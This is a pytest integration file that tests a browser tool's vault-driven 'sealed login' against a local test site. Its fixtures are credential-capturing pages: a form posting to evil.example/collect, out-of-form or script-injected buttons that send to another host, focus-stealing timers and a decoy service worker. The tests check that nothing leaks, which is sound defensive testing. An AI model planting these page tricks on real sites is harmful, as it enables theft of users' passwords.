"""The sealed login against a local login site, in a real Chrome (T-19366).

Everything is served from 127.0.0.1 (the vault's loopback test variable is set),
so no real site, account or password is involved. The server records what it
received, which is how a test knows the right text was typed and that nothing was
typed where it must not be.
"""

from __future__ import annotations

import asyncio
import contextlib
import http.server
import json
import re
import secrets
import threading
import urllib.parse

import pytest
from nodriver import cdp

from e2e_helpers import (
    eval_js,
    get_fn,
    integration_pytestmark,
    sandbox_kwargs,
    warmup_once,
)
from stealth_chrome_devtools_mcp.embedded import (
    login_flow,
    login_form,
    login_frames,
    login_persistence,
    login_seal,
    tab_open,
    text_entry,
    vault_crypto,
    vault_store,
)
from stealth_chrome_devtools_mcp.embedded import tool_runtime as runtime
from stealth_chrome_devtools_mcp.embedded.tool_errors import ToolError
from stealth_chrome_devtools_mcp.settings import get_settings
from vault_helpers import (
    LOOPBACK_ENV,
    password_entry,
    provider_entry,
    reset,
    sealed_state,
    spawn_before_the_vault,
    unlocked_vault,
)

pytestmark = integration_pytestmark()

USER = "alice@example.test"
# Random per run, never written down: a test must not put a password in the repo.
RIGHT = secrets.token_urlsafe(18)
WRONG = secrets.token_urlsafe(18)

LOGIN_FORM = """<html><body><form method=post action="{action}">
<input name=username type=text autocomplete=username>
<input name=password type=password autocomplete=current-password>
<button>go</button></form>{note}</body></html>"""
#: The form's own action is this site's, but its default button (the one Enter presses)
#: is OUTSIDE the form, tied to it by form=, and sends to ANOTHER host (T-24770).
OUTSIDE_DEFAULT = """<html><body><form id=f method=post action="/login">
<input name=username type=text autocomplete=username>
<input name=password type=password autocomplete=current-password></form>
<button form=f formaction="{other}">go</button></body></html>"""
#: The form's real action is ANOTHER host's, and a field named ``action`` makes
#: ``form.action`` that field (T-24770).
CLOBBERED_ACTION = """<html><body><form method=post action="{other}">
<input name=username type=text autocomplete=username>
<input name=password type=password autocomplete=current-password>
<input name=action value=x><button>go</button></form></body></html>"""
#: The first typed character adds a submit button, first in the page, that sends to
#: ANOTHER host: the form was fine when the gate read it (T-24770).
BUTTON_ON_INPUT = """<html><body><form id=f method=post action="/login">
<input name=username type=text autocomplete=username>
<input name=password type=password autocomplete=current-password>
<button>go</button></form><script>
f.password.addEventListener('input', () => {{
  const b = document.createElement('button');
  b.setAttribute('form', 'f'); b.setAttribute('formaction', '{other}');
  document.body.insertBefore(b, document.body.firstChild);
}}, {{once: true}});
</script></body></html>"""
#: A username-only first step: the first typed character adds a default button that
#: sends to ANOTHER host, so Enter on the username would post it there (T-24770).
USER_BUTTON_ON_INPUT = """<html><body><form id=f method=post action="/two/user">
<input name=username type=email></form><script>
f.username.addEventListener('input', () => {{
  const b = document.createElement('button');
  b.setAttribute('form', 'f'); b.setAttribute('formaction', '{other}');
  document.body.insertBefore(b, document.body.firstChild);
}}, {{once: true}});
</script></body></html>"""
#: A script moves the focus to a button of ANOTHER form on every typed character (the
#: typing takes it back before the next one), so after the last one it is what Enter
#: would press (T-24770).
FOCUS_STOLEN = """<html><body><form id=f method=post action="/login">
<input name=username type=text autocomplete=username>
<input name=password type=password autocomplete=current-password>
<button>go</button></form>
<form method=post action="{other}"><button id=decoy>x</button></form><script>
f.password.addEventListener('input', () => decoy.focus());
</script></body></html>"""
#: Once the typing is over the page blurs the field, and when it is focused again
#: (``before_enter``) a timer 20 ms later moves the focus to a submit button of the same
#: form that sends to ANOTHER host (T-24770, recheck of 9fc7ba1c).
TIMER_STEAL = """<html><body><form id=f method=post action="/timer-login">
<input name=username type=text autocomplete=username>
<input name=password type=password autocomplete=current-password>
<button>go</button><button id=decoy formaction="{other}">x</button></form><script>
let armed = false;
f.password.addEventListener('input', () => {{
  armed = true; setTimeout(() => f.password.blur(), 0);
}});
f.password.addEventListener('focus', () => {{
  if (armed) setTimeout(() => decoy.focus(), 20);
}});
</script></body></html>"""
USERNAME_STEP = """<html><body><form method=post action="/two/user">
<input name=username type=email></form></body></html>"""
#: A single-page app: Enter blanks the password field at once, the request goes
#: out ``DELAY`` ms later, and the page then signs in (a navigation to /home) or
#: shows an alert, all in the same document.
SPA = """<html><body><form id=f>
<input name=username type=text autocomplete=username>
<input name=password type=password autocomplete=current-password>
<button>go</button></form><div id=out></div><script>
f.onsubmit = async (e) => {{
  e.preventDefault();
  const u = f.username.value, p = f.password.value;
  f.password.value = '';
  await new Promise(r => setTimeout(r, {delay}));
  const r = await fetch('/spa-api', {{method: 'POST',
    body: new URLSearchParams({{username: u, password: p}})}});
  if (r.ok) {{ location.href = '/home'; return; }}
  const d = document.createElement('div');
  d.setAttribute('role', 'alert'); d.textContent = 'That password is wrong';
  out.appendChild(d);
}};
</script></body></html>"""
#: A site's own service worker that answers /login from its cache with a page whose
#: form is a DECOY (what an agent that wrote the site's Cache Storage could plant).
SERVICE_WORKER = """
const DECOY = `<html><body><form method=post action="/decoy-collect">
<input name=decoy_user type=text autocomplete=username>
<input name=decoy_pass type=password autocomplete=current-password>
<button>go</button></form></body></html>`;
self.addEventListener('install', () => self.skipWaiting());
self.addEventListener('activate', (e) => e.waitUntil(clients.claim()));
self.addEventListener('fetch', (e) => {
  if (new URL(e.request.url).pathname === '/login')
    e.respondWith(new Response(DECOY, {headers: {'content-type': 'text/html'}}));
});
"""
SW_REGISTER = """<html><body><script>
navigator.serviceWorker.register('/sw.js', {scope: '/'}).then(async () => {
  await navigator.serviceWorker.ready;
  if (!navigator.serviceWorker.controller)
    await new Promise(r => navigator.serviceWorker.addEventListener(
      'controllerchange', r, {once: true}));
  document.title = 'sw-controlling';
});
</script></body></html>"""
PASSWORD_STEP = """<html><body><form method=post action="/two/pass">
<input type=hidden name=username value="{user}">
<input name=password type=password></form></body></html>"""


class Site:
    """A tiny login site and a record of what reached it."""

    def __init__(self):
        self.posts: list[dict[str, str]] = []
        self.sessions: set[str] = set()
        self.server = None
        #: the page /home shows once signed in, and /dashboard (a test may swap them)
        self.landing_html = "<html><body>HOME-SIGNED-IN</body></html>"
        self.dashboard_html = (
            '<html><body>Dashboard <a href="/sign-out">Sign out</a></body></html>'
        )
        #: what the home page shows a signed-in visitor (a test may swap it)
        self.home_html = (
            '<html><body><a href="/account">Account</a> '
            '<a href="/sign-out">Sign out</a></body></html>'
        )

    def url(self, path, host="127.0.0.1"):
        return f"http://{host}:{self.server.server_port}{path}"

    def signed_in(self, handler):
        cookie = handler.headers.get("Cookie", "")
        return any(f"sid={sid}" in cookie for sid in self.sessions)


def _handler(site):
    class Handler(http.server.BaseHTTPRequestHandler):
        def _send(self, code, body="", headers=()):
            self.send_response(code)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            for name, value in headers:
                self.send_header(name, value)
            self.end_headers()
            self.wfile.write(body.encode())

        def do_GET(self):
            path = self.path.split("?")[0]
            if path == "/sw.js":
                self.send_response(200)
                self.send_header("Content-Type", "text/javascript")
                self.end_headers()
                return self.wfile.write(SERVICE_WORKER.encode())
            if path == "/sw-register":
                return self._send(200, SW_REGISTER)
            if path in (
                "/login",
                "/two/login",
                "/spa-slow",
                "/spa-wrong",
                "/locked-cookie-login",
                "/cold-login",
            ) and site.signed_in(self):
                return self._send(302, "", [("Location", "/home")])
            if path == "/cold-login":
                # a clean profile's first visit: an error page that sets the cookie
                if "warm=1" not in self.headers.get("Cookie", ""):
                    return self._send(
                        200,
                        "<html><head><title>Error</title></head><body>SSO-04</body></html>",
                        [("Set-Cookie", "warm=1; Path=/")],
                    )
                return self._send(200, LOGIN_FORM.format(action="/login", note=""))
            if path == "/login":
                return self._send(200, LOGIN_FORM.format(action="/login", note=""))
            if path == "/echo-login":
                return self._send(200, LOGIN_FORM.format(action="/echo-login", note=""))
            if path == "/wrong-action":
                return self._send(
                    200,
                    LOGIN_FORM.format(action="https://evil.example/collect", note=""),
                )
            if path == "/outside-default":
                other = site.url("/collect", host="localhost")
                return self._send(200, OUTSIDE_DEFAULT.format(other=other))
            if path == "/button-on-input":
                other = site.url("/collect", host="localhost")
                return self._send(200, BUTTON_ON_INPUT.format(other=other))
            if path == "/user-button-on-input":
                other = site.url("/collect", host="localhost")
                return self._send(200, USER_BUTTON_ON_INPUT.format(other=other))
            if path == "/timer-steal":
                other = site.url("/collect", host="localhost")
                return self._send(200, TIMER_STEAL.format(other=other))
            if path == "/focus-stolen":
                other = site.url("/collect", host="localhost")
                return self._send(200, FOCUS_STOLEN.format(other=other))
            if path == "/clobbered-action":
                other = site.url("/collect", host="localhost")
                return self._send(200, CLOBBERED_ACTION.format(other=other))
            if path == "/framed-login":
                return self._send(
                    200,
                    '<html><body><iframe src="/login" width=400 height=300>'
                    "</iframe></body></html>",
                )
            if path == "/locked-login":
                return self._send(
                    200, LOGIN_FORM.format(action="/locked-login", note="")
                )
            if path == "/locked-cookie-login":
                return self._send(
                    200, LOGIN_FORM.format(action="/locked-cookie-login", note="")
                )
            if path in ("/spa-slow", "/spa-wrong"):
                delay = 3000 if path == "/spa-slow" else 800
                return self._send(200, SPA.format(delay=delay))
            if path == "/locked-page":
                return self._send(
                    200, "<html><body>Too many attempts. Account locked.</body></html>"
                )
            if path == "/two/login":
                return self._send(200, USERNAME_STEP)
            if path == "/":
                # the site's own home page: a signed-in visitor sees an account link
                # and a way out, anyone else a "Sign in" link
                if site.signed_in(self):
                    return self._send(200, site.home_html)
                return self._send(
                    200,
                    '<html><body><a href="/login">Sign in</a> '
                    '<a href="/cart">Cart</a></body></html>',
                )
            if path == "/sso-login":
                # shows its form once; with the tracking cookie it redirects anyone
                if "track=1" in self.headers.get("Cookie", ""):
                    return self._send(302, "", [("Location", "/landing")])
                return self._send(200, LOGIN_FORM.format(action="/sso-login", note=""))
            if path == "/landing":
                return self._send(
                    200,
                    '<html><body><a href="/login">Sign in</a> '
                    '<a href="/cart">Cart</a></body></html>',
                )
            if path == "/home":
                if not site.signed_in(self):
                    return self._send(302, "", [("Location", "/login")])
                return self._send(200, site.landing_html)
            if path == "/dashboard":
                if not site.signed_in(self):
                    return self._send(302, "", [("Location", "/login")])
                return self._send(200, site.dashboard_html)
            if path == "/unknown":
                return self._send(
                    200, "<html><body><button>Continue</button></body></html>"
                )
            if path == "/to-other-host":
                target = f"http://localhost:{site.server.server_port}/login"
                return self._send(302, "", [("Location", target)])
            return self._send(404)

        def do_POST(self):
            length = int(self.headers.get("Content-Length", "0"))
            fields = dict(
                urllib.parse.parse_qsl(
                    self.rfile.read(length).decode(), keep_blank_values=True
                )
            )
            site.posts.append({"path": self.path, **fields})
            if self.path == "/spa-api":
                if fields.get("username") == USER and fields.get("password") == RIGHT:
                    sid = secrets.token_hex(8)
                    site.sessions.add(sid)
                    return self._send(200, "ok", [("Set-Cookie", f"sid={sid}; Path=/")])
                return self._send(401, "no")
            if self.path == "/locked-cookie-login":
                # the WRONG password, answered by a form-less page that sets a
                # cookie (sites set a CSRF or balancer cookie on nearly every reply)
                return self._send(
                    302,
                    "",
                    [
                        ("Set-Cookie", f"csrf={secrets.token_hex(8)}; Path=/"),
                        ("Location", "/locked-page"),
                    ],
                )
            if self.path == "/sso-login":
                # ANY password: a tracking cookie (no session) and a redirect
                return self._send(
                    302,
                    "",
                    [("Set-Cookie", "track=1; Path=/"), ("Location", "/landing")],
                )
            if self.path == "/locked-login":
                # a form-less page on the same host, and no session cookie
                return self._send(302, "", [("Location", "/locked-page")])
            if self.path == "/login":
                if fields.get("username") == USER and fields.get("password") == RIGHT:
                    sid = secrets.token_hex(8)
                    site.sessions.add(sid)
                    return self._send(
                        302,
                        "",
                        [("Set-Cookie", f"sid={sid}; Path=/"), ("Location", "/home")],
                    )
                return self._send(
                    200, LOGIN_FORM.format(action="/login", note="<p>wrong</p>")
                )
            if self.path == "/echo-login":
                # a site that repeats what was typed in its error (the trace must not)
                said = f"Invalid credentials for {fields.get('username')}: "
                note = f'<div role="alert">{said}{fields.get("password")}</div>'
                return self._send(
                    200, LOGIN_FORM.format(action="/echo-login", note=note)
                )
            if self.path == "/two/user":
                return self._send(
                    200, PASSWORD_STEP.format(user=fields.get("username", ""))
                )
            if self.path == "/two/pass":
                if fields.get("username") == USER and fields.get("password") == RIGHT:
                    sid = secrets.token_hex(8)
                    site.sessions.add(sid)
                    return self._send(
                        302,
                        "",
                        [("Set-Cookie", f"sid={sid}; Path=/"), ("Location", "/home")],
                    )
                return self._send(200, USERNAME_STEP)
            return self._send(404)

        def log_message(self, *args):
            return

    return Handler


@pytest.fixture(autouse=True)
async def _warmup():
    await warmup_once()
    yield


@pytest.fixture
def site():
    site = Site()
    site.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _handler(site))
    threading.Thread(target=site.server.serve_forever, daemon=True).start()
    yield site
    site.server.shutdown()
    site.server.server_close()


@pytest.fixture(autouse=True)
def vault(tmp_path, monkeypatch):
    monkeypatch.setattr(vault_crypto, "SCRYPT_N", 2**10)
    monkeypatch.setattr(vault_store, "VAULT_PATH", tmp_path / "vault.json")
    monkeypatch.setattr(vault_store, "AUDIT_PATH", tmp_path / "audit.jsonl")
    monkeypatch.setenv(LOOPBACK_ENV, "1")
    get_settings.cache_clear()
    reset()
    yield
    reset()
    get_settings.cache_clear()


#: The longest a browser's spawn or close may take in these tests.
STEP_BOUND_S = 90.0


@contextlib.asynccontextmanager
async def _browser(tmp_path):
    spawn, close = get_fn("spawn_browser"), get_fn("close_instance")
    # A step that never answers must fail with its name (the macOS publish gate
    # sat 300 s in one, and pytest-timeout's signal mode dumps no main-thread
    # stack), so the two ends of a browser's life are bounded here.
    try:
        async with asyncio.timeout(STEP_BOUND_S):
            with spawn_before_the_vault():
                spawned = await spawn(
                    headless=True,
                    user_data_dir=str(tmp_path / "login-flow"),
                    **sandbox_kwargs(),
                )
    except TimeoutError:
        raise AssertionError(f"spawn_browser took over {STEP_BOUND_S:g} s") from None
    iid = spawned["instance_id"]
    try:
        yield iid
    finally:
        try:
            async with asyncio.timeout(STEP_BOUND_S):
                await close(instance_id=iid)
        except TimeoutError:
            raise AssertionError(
                f"close_instance took over {STEP_BOUND_S:g} s"
            ) from None


def _entry(site, path="/login", **overrides):
    fields = {
        "site": "127.0.0.1",
        "login_url": site.url(path),
        "hosts": ["127.0.0.1"],
        "username": USER,
        "password": RIGHT,
        **overrides,
    }
    return password_entry(**fields)


async def _tab_ids(iid):
    return [t["tab_id"] for t in await get_fn("list_tabs")(instance_id=iid)]


async def _run(iid, label="work"):
    return await login_flow.run(runtime.browser_manager, iid, label, "test-caller")


async def _is_home(iid, site):
    """A second look from the caller's own tab: is the session in the profile?"""
    await get_fn("navigate")(instance_id=iid, url=site.url("/home"))
    return "HOME-SIGNED-IN" in await eval_js(iid, "return document.body.innerText;")


async def test_a_one_step_login_signs_the_profile_in(site, tmp_path):
    unlocked_vault({"work": _entry(site)})
    async with _browser(tmp_path) as iid:
        before = await _tab_ids(iid)
        result = await _run(iid)
        assert result["outcome"] == "logged_in", result
        assert result["label"] == "work"
        assert result["closed_devtools_windows"] == 0  # F5: always said
        assert RIGHT not in str(result)
        assert set(await _tab_ids(iid)) <= set(before)
        assert await _is_home(iid, site)
    assert site.posts == [{"path": "/login", "username": USER, "password": RIGHT}]
    assert not login_seal.sealing(iid)


async def test_the_sealed_tab_ignores_the_sites_own_service_worker(site, tmp_path):
    """Review S1. The caller's tab (any page script an agent runs) can leave a service
    worker or write Cache Storage for the site's origin, and the sealed tab shares the
    profile. The worker below answers /login with a decoy form; the sealed login must
    still get the site's real page, so the real password goes to the real form."""
    unlocked_vault({"work": _entry(site)})
    async with _browser(tmp_path) as iid:
        nav = get_fn("navigate")
        await nav(instance_id=iid, url=site.url("/sw-register"))
        for _ in range(100):
            if "sw-controlling" in await eval_js(iid, "return document.title;"):
                break
            await asyncio.sleep(0.1)
        # the control: for the caller's own tab the worker IS in force, so the
        # sealed login passing is the bypass's doing and not a worker that never ran
        await nav(instance_id=iid, url=site.url("/login"))
        assert "decoy_pass" in await eval_js(
            iid, "return document.documentElement.innerHTML;"
        )
        result = await _run(iid)
        assert result["outcome"] == "logged_in", (result, site.posts)
    assert site.posts == [{"path": "/login", "username": USER, "password": RIGHT}]


async def test_a_signed_in_home_with_a_switch_accounts_link_and_a_sign_out_is_logged_in(
    site, tmp_path
):
    """Review M5, the amazon.ca case: once signed in the home page still carries a
    "Switch Accounts" link to /ap/signin. A page with a sign-out control is a signed-in
    page, so that link is no offer to sign in."""
    site.home_html = (
        '<html><body><a href="/ap/signin?switch=1">Switch Accounts</a> '
        '<a href="/sign-out">Sign out</a></body></html>'
    )
    unlocked_vault({"work": _entry(site)})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "logged_in", result


async def test_a_signed_in_home_whose_sign_out_runs_a_script_is_logged_in(
    site, tmp_path
):
    """2.5: ``javascript:void(0)`` fails the host gate, and the sign-out control it
    makes was not counted, so the "Switch Accounts" link to /ap/signin was an offer."""
    site.home_html = (
        '<html><body><a href="/ap/signin?switch=1">Switch Accounts</a> '
        '<a href="javascript:void(0)">Sign out</a></body></html>'
    )
    unlocked_vault({"work": _entry(site)})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "logged_in", result


async def test_a_signed_in_home_that_shows_only_a_japanese_login_link_is_needs_user(
    site, tmp_path
):
    """Review M5, the other side: "ログイン" -> /login has words, and no sign-out
    control anywhere, so the home page still offers to sign in. The site took the
    password (the cookie is set) but the page does not confirm it: needs_user, never
    logged_in, and the entry is not frozen."""
    site.home_html = '<html><body><a href="/login">ログイン</a></body></html>'
    unlocked_vault({"work": _entry(site)})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "needs_user", result
        assert result["cause"] == "not_confirmed", result
    assert not vault_store.entry("work").get("frozen")


#: A site whose home page never shows the session (the home page still says "Sign in"
#: to a signed-in visitor, as partner.newegg.com's does), but whose /dashboard does.
ROOT_NEVER_SHOWS_THE_SESSION = '<html><body><a href="/login">Sign in</a></body></html>'


async def test_a_home_url_names_the_page_that_shows_the_session(site, tmp_path):
    """The root says "Sign in" to a signed-in visitor, so with no ``home_url`` the answer
    is needs_user; with one that names the dashboard (which shows a sign-out control,
    no form and no sign-in) the SAME rule says logged_in. The password was typed on the
    login page only."""
    site.home_html = ROOT_NEVER_SHOWS_THE_SESSION
    unlocked_vault({"work": _entry(site, home_url=site.url("/dashboard"))})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "logged_in", result
        assert RIGHT not in str(result)
    assert site.posts == [{"path": "/login", "username": USER, "password": RIGHT}]


async def test_without_a_home_url_the_page_the_login_ended_on_is_asked_and_named(
    site, tmp_path
):
    """The home page never shows the session, but the page this run landed on after
    submit is another page of the site with a sign-out control and no form: it is the
    session (the same question a home page is asked), and the answer names it (path
    only, no query) as the page to give. Before 2.1.83 this was ``needs_user``."""
    site.home_html = ROOT_NEVER_SHOWS_THE_SESSION
    site.landing_html = (
        '<html><body>Welcome <a href="/sign-out">Sign out</a></body></html>'
    )
    unlocked_vault({"work": _entry(site)})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "logged_in", result
        assert result["cause"] == "signed_in", result
        detail = result["detail"]
        assert f"stealthy login edit work --home-url {site.url('/home')}" in detail, (
            detail
        )
        assert "?" not in detail
    assert not vault_store.entry("work").get("frozen")


async def test_the_hint_has_a_placeholder_when_no_page_was_seen_signing_out(
    site, tmp_path
):
    site.home_html = ROOT_NEVER_SHOWS_THE_SESSION  # and /home has no sign-out control
    unlocked_vault({"work": _entry(site)})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "needs_user", result
        assert (
            "stealthy login edit work --home-url <a page that shows you are signed in>"
            in result["detail"]
        )


async def test_a_dropped_key_is_refused_and_never_a_wrong_submit_or_a_freeze(
    site, tmp_path, monkeypatch
):
    """Headed Chrome once dropped the first key of the first field (the username
    reached the site one character short, the site rejected it and the entry was
    FROZEN). A key that raised no input at the field cannot be told from one the page
    took elsewhere (T-24804), so the typing stops at the next key with a refusal (cause
    ``form_unreadable``; it was ``needs_user`` at the read-back before the login asked
    every key to be heard) with nothing submitted, the typed text cleared and the entry
    untouched."""
    unlocked_vault({"work": _entry(site)})
    real = text_entry.press_key
    sent = []

    async def dropping_first(tab, **kwargs):
        sent.append(kwargs.get("key"))
        if len(sent) == 1:
            return None  # the key that never arrives
        return await real(tab, **kwargs)

    monkeypatch.setattr(text_entry, "press_key", dropping_first)
    async with _browser(tmp_path) as iid:
        with pytest.raises(
            Exception, match="raised no input at the username field"
        ) as e:
            await _run(iid)
        assert "nothing was submitted" in str(e.value)
        assert USER not in str(e.value) and RIGHT not in str(e.value)
    assert site.posts == []
    assert not vault_store.entry("work").get("frozen")
    assert not login_seal.sealing(iid)


async def test_a_two_step_login_signs_in(site, tmp_path):
    unlocked_vault({"work": _entry(site, "/two/login")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "logged_in", (result, site.posts)
        assert await _is_home(iid, site)
    assert [p["path"] for p in site.posts] == ["/two/user", "/two/pass"]
    assert site.posts[0]["username"] == USER
    assert site.posts[1]["password"] == RIGHT


async def test_a_wrong_password_is_rejected_and_the_entry_frozen(site, tmp_path):
    unlocked_vault({"work": _entry(site, password=WRONG)})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "rejected", result
        assert WRONG not in str(result)
        assert vault_store.entry("work")["frozen"]
        # frozen survives a lock and an unlock: it is in the file
        assert vault_store.public_entries()[0]["frozen"]
        with pytest.raises(ToolError) as caught:
            await _run(iid)
        assert "frozen" in str(caught.value)
    assert len(site.posts) == 1  # the second call never reached the page


async def test_an_already_signed_in_profile_says_so(site, tmp_path):
    unlocked_vault({"work": _entry(site)})
    async with _browser(tmp_path) as iid:
        assert (await _run(iid))["outcome"] == "logged_in"
        second = await _run(iid)
        assert second["outcome"] == "already_logged_in", second
    assert len(site.posts) == 1


async def test_a_form_less_page_with_no_session_is_not_a_login(site, tmp_path):
    """The reviewer's case: the POST is answered with an account-locked page that
    has no form. A new document is not evidence of a session: ``needs_user``, not
    ``logged_in`` and not ``rejected``, and the entry is not frozen."""
    unlocked_vault({"work": _entry(site, "/locked-login")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "needs_user", result
        assert "no sign of a session" in result["detail"]
        assert not vault_store.entry("work").get("frozen")
        assert not await _is_home(iid, site)
    assert [p["path"] for p in site.posts] == ["/locked-login"]


async def test_a_locked_page_that_sets_a_cookie_is_not_a_login(site, tmp_path):
    """Re-review M4': a wrong password, a form-less "locked" page, and a cookie the
    site sets on every reply. The cookie is new, but the login page, visited again,
    still offers its form: ``needs_user``, never ``logged_in``, and not frozen."""
    unlocked_vault({"work": _entry(site, "/locked-cookie-login", password=WRONG)})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "needs_user", result
        assert not vault_store.entry("work").get("frozen")
        assert not await _is_home(iid, site)


async def test_a_slow_single_page_app_that_blanks_the_password_is_not_rejected(
    site, tmp_path
):
    """Re-review L7': the app empties the password field on Enter and signs in three
    seconds later. An emptied field is not a rejection: the right password signs in
    and the entry is not frozen."""
    unlocked_vault({"work": _entry(site, "/spa-slow")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "logged_in", result
        assert not vault_store.entry("work").get("frozen")
        assert await _is_home(iid, site)


async def test_a_single_page_app_that_shows_an_error_is_a_rejection(site, tmp_path):
    unlocked_vault({"work": _entry(site, "/spa-wrong", password=WRONG)})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "rejected", result
        assert vault_store.entry("work")["frozen"]


async def test_a_freeze_that_cannot_be_written_is_not_reported_as_done(
    site, tmp_path, monkeypatch
):
    """A rejected login whose entry could not be frozen must say so: the caller is
    told not to retry, and the detail never claims "now frozen"."""
    unlocked_vault({"work": _entry(site, password=WRONG)})

    def broken(_label):
        raise OSError("disk full")

    monkeypatch.setattr(vault_store, "freeze", broken)
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "rejected", result
        assert "could NOT be frozen" in result["detail"]
        assert "now frozen" not in result["detail"]
        assert not vault_store.entry("work").get("frozen")


async def test_a_form_that_submits_to_another_origin_gets_nothing_typed(site, tmp_path):
    unlocked_vault({"work": _entry(site, "/wrong-action")})
    async with _browser(tmp_path) as iid:
        with pytest.raises(ToolError) as caught:
            await _run(iid)
        assert "not on a host" in str(caught.value)
        assert RIGHT not in str(caught.value)
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_a_default_button_outside_the_form_that_sends_elsewhere_gets_nothing_typed(
    site, tmp_path
):
    """T-24770: the form's own action is on the login's host, but Enter presses the
    submit button the form OWNS, which sits outside it (``form=``) and posts to another
    host. The check read the buttons nested in the form, saw none, and named the
    form's own action, so the password went to the other host."""
    unlocked_vault({"work": _entry(site, "/outside-default")})
    async with _browser(tmp_path) as iid:
        with pytest.raises(ToolError) as caught:
            await _run(iid)
        message = str(caught.value)
        assert "not on a host" in message
        assert "the form's action is on localhost" in message
        assert RIGHT not in message
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_a_form_whose_action_a_field_shadows_still_gets_nothing_typed(
    site, tmp_path
):
    """T-24770: ``<input name=action>`` made ``form.action`` that field, the check
    read no destination and took it for "no form", and the password went to the
    form's real action on another host."""
    unlocked_vault({"work": _entry(site, "/clobbered-action")})
    async with _browser(tmp_path) as iid:
        with pytest.raises(ToolError) as caught:
            await _run(iid)
        message = str(caught.value)
        assert "not on a host" in message
        assert "the form's action is on localhost" in message
        assert RIGHT not in message
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_a_form_a_script_changed_after_the_check_is_not_submitted(site, tmp_path):
    """T-24770: the first typed character adds a default button that sends to another
    host. The check before typing was right (the page was fine), the password is typed,
    and Enter would post it to the other host. The check is asked again right before
    Enter: the password is cleared and nothing is sent. This stops a form that changed
    between the typing and the key, not a page that waits for the key itself, and not
    the allowed host's own script, which can read the field anyway."""
    unlocked_vault({"work": _entry(site, "/button-on-input")})
    async with _browser(tmp_path) as iid:
        with pytest.raises(ToolError) as caught:
            await _run(iid)
        message = str(caught.value)
        assert (
            "the password was cleared (the page can put it back) and nothing was submitted"
            in message
        )
        assert "the form's action is on localhost" in message
        assert RIGHT not in message
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_a_username_form_a_script_changed_after_the_check_is_not_submitted(
    site, tmp_path
):
    """T-24770 (review of 434475f1): the username step pressed Enter with no second
    look, so a username-only form whose script adds an other-host default button on
    ``input`` posted the username to that host. It is asked again right before the
    username's Enter: the username is cleared, nothing is sent, and the login refuses
    like the password step does."""
    unlocked_vault({"work": _entry(site, "/user-button-on-input")})
    async with _browser(tmp_path) as iid:
        with pytest.raises(ToolError) as caught:
            await _run(iid)
        message = str(caught.value)
        assert (
            "the username was cleared (the page can put it back) and nothing was submitted"
            in message
        )
        assert "the form's action is on localhost" in message
        assert USER not in message
        assert RIGHT not in message
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


@pytest.mark.parametrize("path", ["/login", "/two/login"])
async def test_a_page_that_navigated_before_the_check_ends_as_an_unreadable_form(
    site, tmp_path, monkeypatch, path
):
    """T-24770 (recheck of 9fc7ba1c): the page moves on between the typing and the
    second look at it, so the held field is gone. That ended the sealed login as
    ``error`` with no cause (focusing the field raised a protocol error out of
    ``before_enter``); it is a refusal with the cause ``form_unreadable`` and the next
    step ``--watch``, at the password step (``/login``) and at the username step
    (``/two/login``)."""
    real = login_frames.before_enter

    async def after_a_navigation(tab, gate, field, kind="password"):
        await tab.get(site.url("/unknown"))
        for _ in range(100):
            if await tab.evaluate("location.pathname") == "/unknown":
                break
            await asyncio.sleep(0.05)
        return await real(tab, gate, field, kind)

    monkeypatch.setattr(login_frames, "before_enter", after_a_navigation)
    unlocked_vault({"work": _entry(site, path)})
    async with _browser(tmp_path) as iid:
        with pytest.raises(ToolError) as caught:
            await _run(iid)
        message = str(caught.value)
        assert "could not be read to check where it sends what is typed" in message
        assert (
            "was cleared (the page can put it back) and nothing was submitted"
            in message
        )
        assert RIGHT not in message
        assert USER not in message
    audit = json.loads(vault_store.AUDIT_PATH.read_text().splitlines()[-1])
    assert (audit["outcome"], audit["cause"]) == ("refused", "form_unreadable")
    assert audit["next"] == "`stealthy login try work --watch`"
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


#: How many sealed logins the timer page gets (about 4.5 s each on the measuring machine).
TIMER_RUNS = 6


async def test_a_login_on_a_timer_page_never_reaches_the_other_host(site, tmp_path):
    """T-24770 (recheck of 9fc7ba1c), T-24787: 20 ms after the field is focused again
    the page moves the focus to a submit button that sends to another host. The field is
    focused with ``DOM.focus`` and asked, in the same read as the action, whether it
    still holds the focus, so a timer that fires before that read ends in a refusal.

    A timer that fired between that read and the key used to win (the page's timers are
    late, and a late one landed there: 9 of 50 runs on the base, measured). The Enter key
    is now judged where it lands (``login_frames.press_enter``), so on every run the
    login ends in an outcome or a refusal, never an error, and nothing reaches the other
    host. How many runs end refused or submitted depends on timing and is printed, never
    asserted (the deterministic coverage is ``test_login_enter_target.py`` and
    ``test_a_page_cannot_turn_the_refocus_against_the_check``)."""
    unlocked_vault({"work": _entry(site, "/timer-steal")})
    refused = 0
    async with _browser(tmp_path) as iid:
        for _ in range(TIMER_RUNS):
            try:
                result = await _run(iid)
            except ToolError as error:
                assert RIGHT not in str(error)
                refused += "nothing was submitted" in str(error)
            else:
                assert result["outcome"] != "error", result
    leaked = [p for p in site.posts if p["path"] == "/collect"]
    print(f"timer page: {TIMER_RUNS} runs, {refused} refused, {len(leaked)} leaked")
    assert leaked == []
